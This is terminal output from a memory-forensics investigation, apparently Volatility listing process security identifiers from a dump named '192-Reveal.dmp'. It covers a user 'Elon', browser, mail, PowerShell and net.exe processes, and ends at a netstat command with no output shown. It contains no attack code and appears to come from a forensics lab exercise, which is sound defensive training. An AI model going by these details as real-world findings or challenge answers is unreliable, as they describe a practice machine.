4296    ShellExperienc  S-1-5-5-0-277248        Logon Session
4296    ShellExperienc  S-1-2-0 Local (Users with the ability to log in locally)
4296    ShellExperienc  S-1-5-64-10     NTLM Authentication
4296    ShellExperienc  S-1-16-4096     Low Mandatory Level
4780    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
4780    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
4780    RuntimeBroker.  S-1-1-0 Everyone
4780    RuntimeBroker.  S-1-5-114       Local Account (Member of Administrators)
4780    RuntimeBroker.  S-1-5-32-544    Administrators
4780    RuntimeBroker.  S-1-5-32-545    Users
4780    RuntimeBroker.  S-1-5-4 Interactive
4780    RuntimeBroker.  S-1-2-1 Console Logon (Users who are logged onto the physical console)
4780    RuntimeBroker.  S-1-5-11        Authenticated Users
4780    RuntimeBroker.  S-1-5-15        This Organization
4780    RuntimeBroker.  S-1-5-113       Local Account
4780    RuntimeBroker.  S-1-5-5-0-277248        Logon Session
4780    RuntimeBroker.  S-1-2-0 Local (Users with the ability to log in locally)
4780    RuntimeBroker.  S-1-5-64-10     NTLM Authentication
4780    RuntimeBroker.  S-1-16-8192     Medium Mandatory Level
1200    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
1200    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
1200    msedge.exe      S-1-1-0 Everyone
1200    msedge.exe      S-1-5-114       Local Account (Member of Administrators)
1200    msedge.exe      S-1-5-32-544    Administrators
1200    msedge.exe      S-1-5-32-545    Users
1200    msedge.exe      S-1-5-4 Interactive
1200    msedge.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
1200    msedge.exe      S-1-5-11        Authenticated Users
1200    msedge.exe      S-1-5-15        This Organization
1200    msedge.exe      S-1-5-113       Local Account
1200    msedge.exe      S-1-5-5-0-277248        Logon Session
1200    msedge.exe      S-1-2-0 Local (Users with the ability to log in locally)
1200    msedge.exe      S-1-5-64-10     NTLM Authentication
1200    msedge.exe      S-1-16-0        Untrusted Mandatory Level
1728    MicrosoftEdgeU  S-1-5-18        Local System
1728    MicrosoftEdgeU  S-1-5-32-544    Administrators
1728    MicrosoftEdgeU  S-1-1-0 Everyone
1728    MicrosoftEdgeU  S-1-5-11        Authenticated Users
1728    MicrosoftEdgeU  S-1-16-16384    System Mandatory Level
5364    thunderbird.ex  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
5364    thunderbird.ex  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
5364    thunderbird.ex  S-1-1-0 Everyone
5364    thunderbird.ex  S-1-5-114       Local Account (Member of Administrators)
5364    thunderbird.ex  S-1-5-32-544    Administrators
5364    thunderbird.ex  S-1-5-32-545    Users
5364    thunderbird.ex  S-1-5-4 Interactive
5364    thunderbird.ex  S-1-2-1 Console Logon (Users who are logged onto the physical console)
5364    thunderbird.ex  S-1-5-11        Authenticated Users
5364    thunderbird.ex  S-1-5-15        This Organization
5364    thunderbird.ex  S-1-5-113       Local Account
5364    thunderbird.ex  S-1-5-5-0-277248        Logon Session
5364    thunderbird.ex  S-1-2-0 Local (Users with the ability to log in locally)
5364    thunderbird.ex  S-1-5-64-10     NTLM Authentication
5364    thunderbird.ex  S-1-16-8192     Medium Mandatory Level
4492    thunderbird.ex  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
4492    thunderbird.ex  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
4492    thunderbird.ex  S-1-1-0 Everyone
4492    thunderbird.ex  S-1-5-114       Local Account (Member of Administrators)
4492    thunderbird.ex  S-1-5-32-544    Administrators
4492    thunderbird.ex  S-1-5-32-545    Users
4492    thunderbird.ex  S-1-5-4 Interactive
4492    thunderbird.ex  S-1-2-1 Console Logon (Users who are logged onto the physical console)
4492    thunderbird.ex  S-1-5-11        Authenticated Users
4492    thunderbird.ex  S-1-5-15        This Organization
4492    thunderbird.ex  S-1-5-113       Local Account
4492    thunderbird.ex  S-1-5-5-0-277248        Logon Session
4492    thunderbird.ex  S-1-2-0 Local (Users with the ability to log in locally)
4492    thunderbird.ex  S-1-5-64-10     NTLM Authentication
4492    thunderbird.ex  S-1-16-4096     Low Mandatory Level
8600    thunderbird.ex  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
8600    thunderbird.ex  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
8600    thunderbird.ex  S-1-1-0 Everyone
8600    thunderbird.ex  S-1-5-114       Local Account (Member of Administrators)
8600    thunderbird.ex  S-1-5-32-544    Administrators
8600    thunderbird.ex  S-1-5-32-545    Users
8600    thunderbird.ex  S-1-5-4 Interactive
8600    thunderbird.ex  S-1-2-1 Console Logon (Users who are logged onto the physical console)
8600    thunderbird.ex  S-1-5-11        Authenticated Users
8600    thunderbird.ex  S-1-5-15        This Organization
8600    thunderbird.ex  S-1-5-113       Local Account
8600    thunderbird.ex  S-1-5-5-0-277248        Logon Session
8600    thunderbird.ex  S-1-2-0 Local (Users with the ability to log in locally)
8600    thunderbird.ex  S-1-5-64-10     NTLM Authentication
8600    thunderbird.ex  S-1-16-4096     Low Mandatory Level
8332    thunderbird.ex  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
8332    thunderbird.ex  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
8332    thunderbird.ex  S-1-1-0 Everyone
8332    thunderbird.ex  S-1-5-114       Local Account (Member of Administrators)
8332    thunderbird.ex  S-1-5-32-544    Administrators
8332    thunderbird.ex  S-1-5-32-545    Users
8332    thunderbird.ex  S-1-5-4 Interactive
8332    thunderbird.ex  S-1-2-1 Console Logon (Users who are logged onto the physical console)
8332    thunderbird.ex  S-1-5-11        Authenticated Users
8332    thunderbird.ex  S-1-5-15        This Organization
8332    thunderbird.ex  S-1-5-113       Local Account
8332    thunderbird.ex  S-1-5-5-0-277248        Logon Session
8332    thunderbird.ex  S-1-2-0 Local (Users with the ability to log in locally)
8332    thunderbird.ex  S-1-5-64-10     NTLM Authentication
8332    thunderbird.ex  S-1-16-4096     Low Mandatory Level
7160    SearchApp.exe   S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
7160    SearchApp.exe   S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
7160    SearchApp.exe   S-1-1-0 Everyone
7160    SearchApp.exe   S-1-5-114       Local Account (Member of Administrators)
7160    SearchApp.exe   S-1-5-32-544    Administrators
7160    SearchApp.exe   S-1-5-32-545    Users
7160    SearchApp.exe   S-1-5-4 Interactive
7160    SearchApp.exe   S-1-2-1 Console Logon (Users who are logged onto the physical console)
7160    SearchApp.exe   S-1-5-11        Authenticated Users
7160    SearchApp.exe   S-1-5-15        This Organization
7160    SearchApp.exe   S-1-5-113       Local Account
7160    SearchApp.exe   S-1-5-5-0-277248        Logon Session
7160    SearchApp.exe   S-1-2-0 Local (Users with the ability to log in locally)
7160    SearchApp.exe   S-1-5-64-10     NTLM Authentication
7160    SearchApp.exe   S-1-16-4096     Low Mandatory Level
7460    OfficeClickToR  S-1-5-18        Local System
7460    OfficeClickToR  S-1-5-32-544    Administrators
7460    OfficeClickToR  S-1-1-0 Everyone
7460    OfficeClickToR  S-1-5-11        Authenticated Users
7460    OfficeClickToR  S-1-16-16384    System Mandatory Level
8280    SkypeBackgroun  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
8280    SkypeBackgroun  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
8280    SkypeBackgroun  S-1-1-0 Everyone
8280    SkypeBackgroun  S-1-5-114       Local Account (Member of Administrators)
8280    SkypeBackgroun  S-1-5-32-544    Administrators
8280    SkypeBackgroun  S-1-5-32-545    Users
8280    SkypeBackgroun  S-1-5-4 Interactive
8280    SkypeBackgroun  S-1-2-1 Console Logon (Users who are logged onto the physical console)
8280    SkypeBackgroun  S-1-5-11        Authenticated Users
8280    SkypeBackgroun  S-1-5-15        This Organization
8280    SkypeBackgroun  S-1-5-113       Local Account
8280    SkypeBackgroun  S-1-5-5-0-277248        Logon Session
8280    SkypeBackgroun  S-1-2-0 Local (Users with the ability to log in locally)
8280    SkypeBackgroun  S-1-5-64-10     NTLM Authentication
8280    SkypeBackgroun  S-1-16-4096     Low Mandatory Level
8544    dllhost.exe     S-1-5-18        Local System
8544    dllhost.exe     S-1-5-32-544    Administrators
8544    dllhost.exe     S-1-1-0 Everyone
8544    dllhost.exe     S-1-5-11        Authenticated Users
8544    dllhost.exe     S-1-16-16384    System Mandatory Level
8720    notepad.exe     S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
8720    notepad.exe     S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
8720    notepad.exe     S-1-1-0 Everyone
8720    notepad.exe     S-1-5-114       Local Account (Member of Administrators)
8720    notepad.exe     S-1-5-32-544    Administrators
8720    notepad.exe     S-1-5-32-545    Users
8720    notepad.exe     S-1-5-4 Interactive
8720    notepad.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
8720    notepad.exe     S-1-5-11        Authenticated Users
8720    notepad.exe     S-1-5-15        This Organization
8720    notepad.exe     S-1-5-113       Local Account
8720    notepad.exe     S-1-5-5-0-277248        Logon Session
8720    notepad.exe     S-1-2-0 Local (Users with the ability to log in locally)
8720    notepad.exe     S-1-5-64-10     NTLM Authentication
8720    notepad.exe     S-1-16-8192     Medium Mandatory Level
3644    thunderbird.ex  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
3644    thunderbird.ex  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
3644    thunderbird.ex  S-1-1-0 Everyone
3644    thunderbird.ex  S-1-5-114       Local Account (Member of Administrators)
3644    thunderbird.ex  S-1-5-32-544    Administrators
3644    thunderbird.ex  S-1-5-32-545    Users
3644    thunderbird.ex  S-1-5-4 Interactive
3644    thunderbird.ex  S-1-2-1 Console Logon (Users who are logged onto the physical console)
3644    thunderbird.ex  S-1-5-11        Authenticated Users
3644    thunderbird.ex  S-1-5-15        This Organization
3644    thunderbird.ex  S-1-5-113       Local Account
3644    thunderbird.ex  S-1-5-5-0-277248        Logon Session
3644    thunderbird.ex  S-1-2-0 Local (Users with the ability to log in locally)
3644    thunderbird.ex  S-1-5-64-10     NTLM Authentication
3644    thunderbird.ex  S-1-16-4096     Low Mandatory Level
3004    thunderbird.ex  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
3004    thunderbird.ex  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
3004    thunderbird.ex  S-1-1-0 Everyone
3004    thunderbird.ex  S-1-5-114       Local Account (Member of Administrators)
3004    thunderbird.ex  S-1-5-32-544    Administrators
3004    thunderbird.ex  S-1-5-32-545    Users
3004    thunderbird.ex  S-1-5-4 Interactive
3004    thunderbird.ex  S-1-2-1 Console Logon (Users who are logged onto the physical console)
3004    thunderbird.ex  S-1-5-11        Authenticated Users
3004    thunderbird.ex  S-1-5-15        This Organization
3004    thunderbird.ex  S-1-5-113       Local Account
3004    thunderbird.ex  S-1-5-5-0-277248        Logon Session
3004    thunderbird.ex  S-1-2-0 Local (Users with the ability to log in locally)
3004    thunderbird.ex  S-1-5-64-10     NTLM Authentication
3004    thunderbird.ex  S-1-16-0        Untrusted Mandatory Level
6568    Calculator.exe  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
6568    Calculator.exe  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
6568    Calculator.exe  S-1-1-0 Everyone
6568    Calculator.exe  S-1-5-114       Local Account (Member of Administrators)
6568    Calculator.exe  S-1-5-32-544    Administrators
6568    Calculator.exe  S-1-5-32-545    Users
6568    Calculator.exe  S-1-5-4 Interactive
6568    Calculator.exe  S-1-2-1 Console Logon (Users who are logged onto the physical console)
6568    Calculator.exe  S-1-5-11        Authenticated Users
6568    Calculator.exe  S-1-5-15        This Organization
6568    Calculator.exe  S-1-5-113       Local Account
6568    Calculator.exe  S-1-5-5-0-277248        Logon Session
6568    Calculator.exe  S-1-2-0 Local (Users with the ability to log in locally)
6568    Calculator.exe  S-1-5-64-10     NTLM Authentication
6568    Calculator.exe  S-1-16-4096     Low Mandatory Level
1400    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
1400    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
1400    RuntimeBroker.  S-1-1-0 Everyone
1400    RuntimeBroker.  S-1-5-114       Local Account (Member of Administrators)
1400    RuntimeBroker.  S-1-5-32-544    Administrators
1400    RuntimeBroker.  S-1-5-32-545    Users
1400    RuntimeBroker.  S-1-5-4 Interactive
1400    RuntimeBroker.  S-1-2-1 Console Logon (Users who are logged onto the physical console)
1400    RuntimeBroker.  S-1-5-11        Authenticated Users
1400    RuntimeBroker.  S-1-5-15        This Organization
1400    RuntimeBroker.  S-1-5-113       Local Account
1400    RuntimeBroker.  S-1-5-5-0-277248        Logon Session
1400    RuntimeBroker.  S-1-2-0 Local (Users with the ability to log in locally)
1400    RuntimeBroker.  S-1-5-64-10     NTLM Authentication
1400    RuntimeBroker.  S-1-16-8192     Medium Mandatory Level
1608    taskhostw.exe   S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
1608    taskhostw.exe   S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
1608    taskhostw.exe   S-1-1-0 Everyone
1608    taskhostw.exe   S-1-5-114       Local Account (Member of Administrators)
1608    taskhostw.exe   S-1-5-32-544    Administrators
1608    taskhostw.exe   S-1-5-32-545    Users
1608    taskhostw.exe   S-1-5-4 Interactive
1608    taskhostw.exe   S-1-2-1 Console Logon (Users who are logged onto the physical console)
1608    taskhostw.exe   S-1-5-11        Authenticated Users
1608    taskhostw.exe   S-1-5-15        This Organization
1608    taskhostw.exe   S-1-5-113       Local Account
1608    taskhostw.exe   S-1-5-5-0-277248        Logon Session
1608    taskhostw.exe   S-1-2-0 Local (Users with the ability to log in locally)
1608    taskhostw.exe   S-1-5-64-10     NTLM Authentication
1608    taskhostw.exe   S-1-16-12288    High Mandatory Level
9340    svchost.exe     S-1-5-18        Local System
9340    svchost.exe     S-1-16-16384    System Mandatory Level
9340    svchost.exe     S-1-1-0 Everyone
9340    svchost.exe     S-1-5-32-545    Users
9340    svchost.exe     S-1-5-6 Service
9340    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
9340    svchost.exe     S-1-5-11        Authenticated Users
9340    svchost.exe     S-1-5-15        This Organization
9340    svchost.exe     S-1-5-80-1577343513-2244782562-3500840712-2807016722-4230555396 WbioSrvc
9340    svchost.exe     S-1-5-5-0-8708186       Logon Session
9340    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
9340    svchost.exe     S-1-5-32-544    Administrators
10108   AppVShNotify.e  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
10108   AppVShNotify.e  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
10108   AppVShNotify.e  S-1-1-0 Everyone
10108   AppVShNotify.e  S-1-5-114       Local Account (Member of Administrators)
10108   AppVShNotify.e  S-1-5-32-544    Administrators
10108   AppVShNotify.e  S-1-5-32-545    Users
10108   AppVShNotify.e  S-1-5-4 Interactive
10108   AppVShNotify.e  S-1-2-1 Console Logon (Users who are logged onto the physical console)
10108   AppVShNotify.e  S-1-5-11        Authenticated Users
10108   AppVShNotify.e  S-1-5-15        This Organization
10108   AppVShNotify.e  S-1-5-113       Local Account
10108   AppVShNotify.e  S-1-5-5-0-277248        Logon Session
10108   AppVShNotify.e  S-1-2-0 Local (Users with the ability to log in locally)
10108   AppVShNotify.e  S-1-5-64-10     NTLM Authentication
10108   AppVShNotify.e  S-1-16-8192     Medium Mandatory Level
9296    SearchIndexer.  S-1-5-18        Local System
9296    SearchIndexer.  S-1-16-16384    System Mandatory Level
9296    SearchIndexer.  S-1-1-0 Everyone
9296    SearchIndexer.  S-1-5-32-545    Users
9296    SearchIndexer.  S-1-5-6 Service
9296    SearchIndexer.  S-1-2-1 Console Logon (Users who are logged onto the physical console)
9296    SearchIndexer.  S-1-5-11        Authenticated Users
9296    SearchIndexer.  S-1-5-15        This Organization
9296    SearchIndexer.  S-1-5-80-117416528-2204451360-1913602512-1355018040-1234992034  WSearch
9296    SearchIndexer.  S-1-5-5-0-10410450      Logon Session
9296    SearchIndexer.  S-1-2-0 Local (Users with the ability to log in locally)
9296    SearchIndexer.  S-1-5-32-544    Administrators
4164    SearchProtocol  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
4164    SearchProtocol  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
4164    SearchProtocol  S-1-1-0 Everyone
4164    SearchProtocol  S-1-5-114       Local Account (Member of Administrators)
4164    SearchProtocol  S-1-5-32-544    Administrators
4164    SearchProtocol  S-1-5-32-545    Users
4164    SearchProtocol  S-1-5-4 Interactive
4164    SearchProtocol  S-1-2-1 Console Logon (Users who are logged onto the physical console)
4164    SearchProtocol  S-1-5-11        Authenticated Users
4164    SearchProtocol  S-1-5-15        This Organization
4164    SearchProtocol  S-1-5-113       Local Account
4164    SearchProtocol  S-1-5-5-0-277248        Logon Session
4164    SearchProtocol  S-1-2-0 Local (Users with the ability to log in locally)
4164    SearchProtocol  S-1-5-64-10     NTLM Authentication
4164    SearchProtocol  S-1-16-8192     Medium Mandatory Level
4464    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
4464    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
4464    msedge.exe      S-1-1-0 Everyone
4464    msedge.exe      S-1-5-114       Local Account (Member of Administrators)
4464    msedge.exe      S-1-5-32-544    Administrators
4464    msedge.exe      S-1-5-32-545    Users
4464    msedge.exe      S-1-5-4 Interactive
4464    msedge.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
4464    msedge.exe      S-1-5-11        Authenticated Users
4464    msedge.exe      S-1-5-15        This Organization
4464    msedge.exe      S-1-5-113       Local Account
4464    msedge.exe      S-1-5-5-0-277248        Logon Session
4464    msedge.exe      S-1-2-0 Local (Users with the ability to log in locally)
4464    msedge.exe      S-1-5-64-10     NTLM Authentication
4464    msedge.exe      S-1-16-0        Untrusted Mandatory Level
10136   msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
10136   msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
10136   msedge.exe      S-1-1-0 Everyone
10136   msedge.exe      S-1-5-114       Local Account (Member of Administrators)
10136   msedge.exe      S-1-5-32-544    Administrators
10136   msedge.exe      S-1-5-32-545    Users
10136   msedge.exe      S-1-5-4 Interactive
10136   msedge.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
10136   msedge.exe      S-1-5-11        Authenticated Users
10136   msedge.exe      S-1-5-15        This Organization
10136   msedge.exe      S-1-5-113       Local Account
10136   msedge.exe      S-1-5-5-0-277248        Logon Session
10136   msedge.exe      S-1-2-0 Local (Users with the ability to log in locally)
10136   msedge.exe      S-1-5-64-10     NTLM Authentication
10136   msedge.exe      S-1-16-0        Untrusted Mandatory Level
1880    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
1880    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
1880    msedge.exe      S-1-1-0 Everyone
1880    msedge.exe      S-1-5-114       Local Account (Member of Administrators)
1880    msedge.exe      S-1-5-32-544    Administrators
1880    msedge.exe      S-1-5-32-545    Users
1880    msedge.exe      S-1-5-4 Interactive
1880    msedge.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
1880    msedge.exe      S-1-5-11        Authenticated Users
1880    msedge.exe      S-1-5-15        This Organization
1880    msedge.exe      S-1-5-113       Local Account
1880    msedge.exe      S-1-5-5-0-277248        Logon Session
1880    msedge.exe      S-1-2-0 Local (Users with the ability to log in locally)
1880    msedge.exe      S-1-5-64-10     NTLM Authentication
1880    msedge.exe      S-1-16-0        Untrusted Mandatory Level
7428    audiodg.exe     S-1-5-19        NT Authority
7428    audiodg.exe     S-1-16-16384    System Mandatory Level
7428    audiodg.exe     S-1-1-0 Everyone
7428    audiodg.exe     S-1-5-32-545    Users
7428    audiodg.exe     S-1-5-6 Service
7428    audiodg.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
7428    audiodg.exe     S-1-5-11        Authenticated Users
7428    audiodg.exe     S-1-5-15        This Organization
7428    audiodg.exe     S-1-5-80-2676549577-1911656217-2625096541-4178041876-1366760775 Audiosrv
7428    audiodg.exe     S-1-5-5-0-98616 Logon Session
7428    audiodg.exe     S-1-2-0 Local (Users with the ability to log in locally)
7428    audiodg.exe     S-1-5-32-1488445330-856673777-1515413738-1380768593-2977925950-2228326386-886087428-2802422674  -
7428    audiodg.exe     S-1-5-32-383293015-3350740429-1839969850-1819881064-1569454686-4198502490-78857879-1413643331   -
7428    audiodg.exe     S-1-5-32-2035927579-283314533-3422103930-3587774809-765962649-3034203285-3544878962-607181067   -
7428    audiodg.exe     S-1-5-32-3659434007-2290108278-1125199667-3679670526-1293081662-2164323352-1777701501-2595986263        -
7428    audiodg.exe     S-1-5-32-11742800-2107441976-3443185924-4134956905-3840447964-3749968454-3843513199-670971053   -
7428    audiodg.exe     S-1-5-32-3523901360-1745872541-794127107-675934034-1867954868-1951917511-1111796624-2052600462  -
1920    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
1920    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
1920    msedge.exe      S-1-1-0 Everyone
1920    msedge.exe      S-1-5-114       Local Account (Member of Administrators)
1920    msedge.exe      S-1-5-32-544    Administrators
1920    msedge.exe      S-1-5-32-545    Users
1920    msedge.exe      S-1-5-4 Interactive
1920    msedge.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
1920    msedge.exe      S-1-5-11        Authenticated Users
1920    msedge.exe      S-1-5-15        This Organization
1920    msedge.exe      S-1-5-113       Local Account
1920    msedge.exe      S-1-5-5-0-277248        Logon Session
1920    msedge.exe      S-1-2-0 Local (Users with the ability to log in locally)
1920    msedge.exe      S-1-5-64-10     NTLM Authentication
1920    msedge.exe      S-1-16-0        Untrusted Mandatory Level
6388    SearchProtocol  S-1-5-18        Local System
6388    SearchProtocol  S-1-16-16384    System Mandatory Level
6388    SearchProtocol  S-1-1-0 Everyone
6388    SearchProtocol  S-1-5-32-545    Users
6388    SearchProtocol  S-1-5-6 Service
6388    SearchProtocol  S-1-2-1 Console Logon (Users who are logged onto the physical console)
6388    SearchProtocol  S-1-5-11        Authenticated Users
6388    SearchProtocol  S-1-5-15        This Organization
6388    SearchProtocol  S-1-5-80-117416528-2204451360-1913602512-1355018040-1234992034  WSearch
6388    SearchProtocol  S-1-5-5-0-10410450      Logon Session
6388    SearchProtocol  S-1-2-0 Local (Users with the ability to log in locally)
6388    SearchProtocol  S-1-5-32-544    Administrators
6404    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
6404    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
6404    msedge.exe      S-1-1-0 Everyone
6404    msedge.exe      S-1-5-114       Local Account (Member of Administrators)
6404    msedge.exe      S-1-5-32-544    Administrators
6404    msedge.exe      S-1-5-32-545    Users
6404    msedge.exe      S-1-5-4 Interactive
6404    msedge.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
6404    msedge.exe      S-1-5-11        Authenticated Users
6404    msedge.exe      S-1-5-15        This Organization
6404    msedge.exe      S-1-5-113       Local Account
6404    msedge.exe      S-1-5-5-0-277248        Logon Session
6404    msedge.exe      S-1-2-0 Local (Users with the ability to log in locally)
6404    msedge.exe      S-1-5-64-10     NTLM Authentication
6404    msedge.exe      S-1-16-0        Untrusted Mandatory Level
8864    SearchFilterHo  S-1-5-18        Local System
8864    SearchFilterHo  S-1-16-8192     Medium Mandatory Level
8864    SearchFilterHo  S-1-1-0 Everyone
8864    SearchFilterHo  S-1-5-32-545    Users
8864    SearchFilterHo  S-1-5-6 Service
8864    SearchFilterHo  S-1-2-1 Console Logon (Users who are logged onto the physical console)
8864    SearchFilterHo  S-1-5-11        Authenticated Users
8864    SearchFilterHo  S-1-5-15        This Organization
8864    SearchFilterHo  S-1-5-80-117416528-2204451360-1913602512-1355018040-1234992034  WSearch
8864    SearchFilterHo  S-1-5-5-0-10410450      Logon Session
8864    SearchFilterHo  S-1-2-0 Local (Users with the ability to log in locally)
8864    SearchFilterHo  S-1-5-32-544    Administrators
2820    smartscreen.ex  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
2820    smartscreen.ex  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
2820    smartscreen.ex  S-1-1-0 Everyone
2820    smartscreen.ex  S-1-5-114       Local Account (Member of Administrators)
2820    smartscreen.ex  S-1-5-32-544    Administrators
2820    smartscreen.ex  S-1-5-32-545    Users
2820    smartscreen.ex  S-1-5-4 Interactive
2820    smartscreen.ex  S-1-2-1 Console Logon (Users who are logged onto the physical console)
2820    smartscreen.ex  S-1-5-11        Authenticated Users
2820    smartscreen.ex  S-1-5-15        This Organization
2820    smartscreen.ex  S-1-5-113       Local Account
2820    smartscreen.ex  S-1-5-5-0-277248        Logon Session
2820    smartscreen.ex  S-1-2-0 Local (Users with the ability to log in locally)
2820    smartscreen.ex  S-1-5-64-10     NTLM Authentication
2820    smartscreen.ex  S-1-16-8192     Medium Mandatory Level
9112    wordpad.exe     S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
9112    wordpad.exe     S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
9112    wordpad.exe     S-1-1-0 Everyone
9112    wordpad.exe     S-1-5-114       Local Account (Member of Administrators)
9112    wordpad.exe     S-1-5-32-544    Administrators
9112    wordpad.exe     S-1-5-32-545    Users
9112    wordpad.exe     S-1-5-4 Interactive
9112    wordpad.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
9112    wordpad.exe     S-1-5-11        Authenticated Users
9112    wordpad.exe     S-1-5-15        This Organization
9112    wordpad.exe     S-1-5-113       Local Account
9112    wordpad.exe     S-1-5-5-0-277248        Logon Session
9112    wordpad.exe     S-1-2-0 Local (Users with the ability to log in locally)
9112    wordpad.exe     S-1-5-64-10     NTLM Authentication
9112    wordpad.exe     S-1-16-12288    High Mandatory Level
3692    powershell.exe  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
3692    powershell.exe  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
3692    powershell.exe  S-1-1-0 Everyone
3692    powershell.exe  S-1-5-114       Local Account (Member of Administrators)
3692    powershell.exe  S-1-5-32-544    Administrators
3692    powershell.exe  S-1-5-32-545    Users
3692    powershell.exe  S-1-5-4 Interactive
3692    powershell.exe  S-1-2-1 Console Logon (Users who are logged onto the physical console)
3692    powershell.exe  S-1-5-11        Authenticated Users
3692    powershell.exe  S-1-5-15        This Organization
3692    powershell.exe  S-1-5-113       Local Account
3692    powershell.exe  S-1-5-5-0-277248        Logon Session
3692    powershell.exe  S-1-2-0 Local (Users with the ability to log in locally)
3692    powershell.exe  S-1-5-64-10     NTLM Authentication
3692    powershell.exe  S-1-16-12288    High Mandatory Level
6892    conhost.exe     S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
6892    conhost.exe     S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
6892    conhost.exe     S-1-1-0 Everyone
6892    conhost.exe     S-1-5-114       Local Account (Member of Administrators)
6892    conhost.exe     S-1-5-32-544    Administrators
6892    conhost.exe     S-1-5-32-545    Users
6892    conhost.exe     S-1-5-4 Interactive
6892    conhost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
6892    conhost.exe     S-1-5-11        Authenticated Users
6892    conhost.exe     S-1-5-15        This Organization
6892    conhost.exe     S-1-5-113       Local Account
6892    conhost.exe     S-1-5-5-0-277248        Logon Session
6892    conhost.exe     S-1-2-0 Local (Users with the ability to log in locally)
6892    conhost.exe     S-1-5-64-10     NTLM Authentication
6892    conhost.exe     S-1-16-12288    High Mandatory Level
2416    net.exe S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
2416    net.exe S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
2416    net.exe S-1-1-0 Everyone
2416    net.exe S-1-5-114       Local Account (Member of Administrators)
2416    net.exe S-1-5-32-544    Administrators
2416    net.exe S-1-5-32-545    Users
2416    net.exe S-1-5-4 Interactive
2416    net.exe S-1-2-1 Console Logon (Users who are logged onto the physical console)
2416    net.exe S-1-5-11        Authenticated Users
2416    net.exe S-1-5-15        This Organization
2416    net.exe S-1-5-113       Local Account
2416    net.exe S-1-5-5-0-277248        Logon Session
2416    net.exe S-1-2-0 Local (Users with the ability to log in locally)
2416    net.exe S-1-5-64-10     NTLM Authentication
2416    net.exe S-1-16-12288    High Mandatory Level
832     svchost.exe     S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
832     svchost.exe     S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
832     svchost.exe     S-1-1-0 Everyone
832     svchost.exe     S-1-5-114       Local Account (Member of Administrators)
832     svchost.exe     S-1-5-32-544    Administrators
832     svchost.exe     S-1-5-32-545    Users
832     svchost.exe     S-1-5-4 Interactive
832     svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
832     svchost.exe     S-1-5-11        Authenticated Users
832     svchost.exe     S-1-5-15        This Organization
832     svchost.exe     S-1-5-113       Local Account
832     svchost.exe     S-1-5-5-0-277248        Logon Session
832     svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
832     svchost.exe     S-1-5-64-10     NTLM Authentication
832     svchost.exe     S-1-16-8192     Medium Mandatory Level
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ vol -f 192-Reveal.dmp windows.netstat.NetStat
